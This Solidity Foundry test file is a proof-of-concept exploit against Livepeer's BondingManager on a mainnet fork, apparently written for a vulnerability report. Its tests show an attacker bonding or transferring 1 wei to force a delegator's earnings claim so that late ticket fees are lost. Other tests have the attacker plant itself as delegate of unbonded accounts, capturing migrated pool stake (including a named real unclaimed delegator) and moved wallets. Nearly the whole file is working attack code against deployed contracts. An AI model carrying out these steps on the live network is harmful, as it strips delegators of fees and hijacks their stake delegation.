// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.9;

import "./base/GovernorBaseTest.sol";
import "contracts/bonding/BondingManager.sol";
import "contracts/pm/TicketBroker.sol";
import "contracts/pm/mixins/interfaces/MTicketBrokerCore.sol";
import "contracts/rounds/RoundsManager.sol";
import "contracts/token/LivepeerToken.sol";

interface IDelegatorPool {
    function claim(address _delegator, uint256 _stake) external;
}

// forge test --match-contract BondingManagerForcedClaimLateFeePoC --fork-url <ARB_MAINNET_RPC_URL> -vvv --fork-block-number 512259100
contract BondingManagerForcedClaimLateFeePoC is GovernorBaseTest {
    BondingManager public immutable BONDING_MANAGER;
    TicketBroker public immutable TICKET_BROKER;
    RoundsManager public immutable ROUNDS_MANAGER;
    LivepeerToken public immutable TOKEN;
    address public immutable MINTER;
    address public immutable L2_MIGRATOR;

    // A real DelegatorPool registered by the L2Migrator
    address public constant DELEGATOR_POOL = 0xDFc452Da1fA53f5DCD1EBc63A3E5f6C5F9139F76;
    address public constant DELEGATOR_POOL_TRANSCODER = 0x525419FF5707190389bfb5C87c375D710F5fCb0E;

    // An unmigrated LIP-73 delegator of the pool's transcoder that has not claimed its migrated stake yet
    address public constant UNCLAIMED_DELEGATOR = 0xDEAf1d7775D198Dfa5eD9f1df7FA664cFDA920F6;
    uint256 public constant UNCLAIMED_DELEGATOR_STAKE = 6488060235392331871770;

    constructor() {
        BONDING_MANAGER = BondingManager(getContract("BondingManager"));
        TICKET_BROKER = TicketBroker(getContract("TicketBroker"));
        ROUNDS_MANAGER = RoundsManager(getContract("RoundsManager"));
        TOKEN = LivepeerToken(getContract("LivepeerToken"));
        MINTER = getContract("Minter");
        L2_MIGRATOR = getContract("L2Migrator");
    }

    uint256 senderPrivateKey = 0xb0b;
    address sender;
    address transcoder;
    address delegator;
    address attacker;
    address pool;
    address freshAccount;
    uint256 baselineSnapshot;

    function setUp() public {
        sender = CHEATS.addr(senderPrivateKey);
        transcoder = newAddr();
        delegator = newAddr();
        attacker = newAddr();
        pool = newAddr();
        freshAccount = newAddr();

        CHEATS.startPrank(MINTER);
        TOKEN.mint(transcoder, 10_000 ether);
        TOKEN.mint(delegator, 1_000 ether);
        TOKEN.mint(attacker, 100);
        TOKEN.mint(pool, 500 ether);
        CHEATS.stopPrank();

        CHEATS.prank(transcoder);
        TOKEN.approve(address(BONDING_MANAGER), type(uint256).max);
        CHEATS.prank(delegator);
        TOKEN.approve(address(BONDING_MANAGER), type(uint256).max);
        CHEATS.prank(attacker);
        TOKEN.approve(address(BONDING_MANAGER), type(uint256).max);
        CHEATS.prank(pool);
        TOKEN.approve(address(BONDING_MANAGER), type(uint256).max);

        CHEATS.deal(sender, 10 ether);
        CHEATS.prank(sender);
        TICKET_BROKER.fundDeposit{ value: 10 ether }();

        // Skip the lock period of the current round
        _nextRound();

        CHEATS.prank(transcoder);
        BONDING_MANAGER.bond(10_000 ether, transcoder);
        CHEATS.prank(transcoder);
        BONDING_MANAGER.transcoder(500000, 500000); // 50% rewardCut, 50% feeShare

        _nextRound();

        CHEATS.prank(delegator);
        BONDING_MANAGER.bond(1_000 ether, transcoder);

        // The attacker holds a 1 wei bond, used for the transferBond() entry point
        CHEATS.prank(attacker);
        BONDING_MANAGER.bond(1, transcoder);

        CHEATS.prank(pool);
        BONDING_MANAGER.bond(500 ether, transcoder);

        _nextRound();

        // Sanity-check: The transcoder is active and the delegator is bonded to it
        assertTrue(BONDING_MANAGER.isActiveTranscoder(transcoder));
        (, , address delegateAddress, , , , ) = BONDING_MANAGER.getDelegator(delegator);
        assertEq(delegateAddress, transcoder);

        baselineSnapshot = CHEATS.snapshotState();
    }

    function testForcedClaimLateFeeGriefing() public {
        // Baseline: The delegator's fee share of a ticket redeemed after reward()
        CHEATS.prank(transcoder);
        BONDING_MANAGER.reward();
        _redeemWinningTicket();
        uint256 expectedFees = _claimEarningsNextRound();
        assertGt(expectedFees, 0);

        CHEATS.revertToState(baselineSnapshot);

        // The transcoder calls reward, which permits third-party claims for the rest of the round
        CHEATS.prank(transcoder);
        BONDING_MANAGER.reward();

        // The attacker forces an earnings claim for the delegator by bonding 1 wei on its behalf
        CHEATS.prank(attacker);
        BONDING_MANAGER.bondForWithHint(1, delegator, transcoder, address(0), address(0), address(0), address(0));

        // Sanity-check: The delegator's lastClaimRound is now the current round
        (, , , , , uint256 lastClaimRound, ) = BONDING_MANAGER.getDelegator(delegator);
        assertEq(lastClaimRound, ROUNDS_MANAGER.currentRound());

        // Unchanged transcoder transaction: A winning ticket is redeemed later in the same round
        _redeemWinningTicket();

        // Consequence 1: The delegator receives none of the fees from the late ticket
        assertEq(_claimEarningsNextRound(), 0);

        // Consequence 2: The fees are not recovered in later rounds
        assertEq(_claimEarningsNextRound(), 0);
    }

    function testForcedClaimLateFeeGriefingViaTransferBond() public {
        CHEATS.prank(transcoder);
        BONDING_MANAGER.reward();

        // The attacker forces an earnings claim for the delegator by transferring its 1 wei bond to it
        CHEATS.prank(attacker);
        BONDING_MANAGER.transferBond(delegator, 1, address(0), address(0), address(0), address(0));

        // Sanity-check: The delegator's lastClaimRound is now the current round
        (, , , , , uint256 lastClaimRound, ) = BONDING_MANAGER.getDelegator(delegator);
        assertEq(lastClaimRound, ROUNDS_MANAGER.currentRound());

        // Unchanged transcoder transaction: A winning ticket is redeemed later in the same round
        _redeemWinningTicket();

        // Consequence: The delegator receives none of the fees from the late ticket
        assertEq(_claimEarningsNextRound(), 0);
    }

    function testPrePlantDelegateViaBondFor() public {
        // The attacker pre-plants itself as the delegate of an account that has never bonded
        CHEATS.prank(attacker);
        BONDING_MANAGER.bondForWithHint(1, freshAccount, attacker, address(0), address(0), address(0), address(0));

        // The account receives its share of the pool via transferBond()
        CHEATS.prank(pool);
        BONDING_MANAGER.transferBond(freshAccount, 500 ether, address(0), address(0), address(0), address(0));

        // Consequence: The whole share is delegated to the attacker instead of the pool's transcoder
        (uint256 bondedAmount, , address delegateAddress, , , , ) = BONDING_MANAGER.getDelegator(freshAccount);
        assertEq(delegateAddress, attacker);
        assertEq(bondedAmount, 500 ether + 1);
    }

    function testPrePlantDelegateViaTransferBond() public {
        // The attacker redelegates its 1 wei bond to itself, which takes effect in the next round
        CHEATS.prank(attacker);
        BONDING_MANAGER.bond(0, attacker);
        _nextRound();

        // The attacker pre-plants itself as the account's delegate by transferring its 1 wei bond
        CHEATS.prank(attacker);
        BONDING_MANAGER.transferBond(freshAccount, 1, address(0), address(0), address(0), address(0));

        // The account receives its share of the pool via transferBond(), e.g. through DelegatorPool.claim()
        CHEATS.prank(pool);
        BONDING_MANAGER.transferBond(freshAccount, 500 ether, address(0), address(0), address(0), address(0));

        // Consequence: The whole share is delegated to the attacker instead of the pool's transcoder
        (uint256 bondedAmount, , address delegateAddress, , , , ) = BONDING_MANAGER.getDelegator(freshAccount);
        assertEq(delegateAddress, attacker);
        assertEq(bondedAmount, 500 ether + 1);
    }

    function testPrePlantDelegateViaDelegatorPoolClaim() public {
        // The attacker pre-plants itself as the delegate of an account that has never bonded
        CHEATS.prank(attacker);
        BONDING_MANAGER.bondForWithHint(
            1,
            UNCLAIMED_DELEGATOR,
            attacker,
            address(0),
            address(0),
            address(0),
            address(0)
        );

        // The L2Migrator claims the account's share of a real DelegatorPool
        CHEATS.prank(L2_MIGRATOR);
        IDelegatorPool(DELEGATOR_POOL).claim(UNCLAIMED_DELEGATOR, UNCLAIMED_DELEGATOR_STAKE);

        // The whole share is delegated to the attacker instead of the pool's transcoder
        (uint256 bondedAmount, , address delegateAddress, , , , ) = BONDING_MANAGER.getDelegator(UNCLAIMED_DELEGATOR);
        assertEq(delegateAddress, attacker);
        assertGt(bondedAmount, 1);
    }

    function testGiftingFrontrunsWalletMove() public {
        // The delegator wants to move its stake to a new wallet that has never bonded
        address newWallet = newAddr();

        // The attacker front-runs the move by bonding 1 wei for the new wallet, which sets the attacker as the new wallet's delegate.
        // Arbitrum has no public mempool, so in practice the attacker has to learn the new wallet's address in advance
        CHEATS.prank(attacker);
        BONDING_MANAGER.bondForWithHint(1, newWallet, attacker, address(0), address(0), address(0), address(0));

        // Unchanged delegator transaction: The delegator moves its whole stake to the new wallet via transferBond()
        CHEATS.prank(delegator);
        BONDING_MANAGER.transferBond(newWallet, 1_000 ether, address(0), address(0), address(0), address(0));

        // Consequence: The new wallet keeps the attacker as its delegate, so the whole stake is delegated to the attacker
        (uint256 bondedAmount, , address delegateAddress, , , , ) = BONDING_MANAGER.getDelegator(newWallet);
        assertEq(delegateAddress, attacker);
        assertEq(bondedAmount, 1_000 ether + 1);
    }

    function _nextRound() internal {
        uint256 nextRoundStartBlock = ROUNDS_MANAGER.currentRoundStartBlock() + ROUNDS_MANAGER.roundLength();
        CHEATS.roll(nextRoundStartBlock);
        // Forks return a zero blockhash for rolled blocks, set one so tickets can be created in the new round
        vm.setBlockhash(nextRoundStartBlock - 1, keccak256(abi.encodePacked(nextRoundStartBlock - 1)));
        ROUNDS_MANAGER.initializeRound();
    }

    function _claimEarningsNextRound() internal returns (uint256 fees) {
        _nextRound();
        CHEATS.prank(delegator);
        BONDING_MANAGER.claimEarnings(0);
        (, fees, , , , , ) = BONDING_MANAGER.getDelegator(delegator);
    }

    function _redeemWinningTicket() internal {
        (MTicketBrokerCore.Ticket memory ticket, bytes memory sig, uint256 rand) = _createSignedTicket(
            transcoder,
            sender,
            1 ether
        );

        CHEATS.prank(transcoder);
        TICKET_BROKER.redeemWinningTicket(ticket, sig, rand);
    }

    function _createSignedTicket(
        address _recipient,
        address _sender,
        uint256 _faceValue
    )
        internal
        returns (
            MTicketBrokerCore.Ticket memory,
            bytes memory,
            uint256
        )
    {
        uint256 recipientRand = 987654321;
        uint256 creationRound = ROUNDS_MANAGER.currentRound();
        bytes32 blockHash = ROUNDS_MANAGER.blockHashForRound(creationRound);

        MTicketBrokerCore.Ticket memory ticket = MTicketBrokerCore.Ticket({
            recipient: _recipient,
            sender: _sender,
            faceValue: _faceValue,
            winProb: type(uint256).max,
            senderNonce: 0,
            recipientRandHash: keccak256(abi.encodePacked(recipientRand)),
            auxData: abi.encodePacked(creationRound, blockHash)
        });

        bytes32 ticketHash = TICKET_BROKER.getTicketHash(ticket);
        bytes32 ethSignedHash = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", ticketHash));
        (uint8 v, bytes32 r, bytes32 s) = CHEATS.sign(senderPrivateKey, ethSignedHash);

        return (ticket, abi.encodePacked(r, s, v), recipientRand);
    }
}
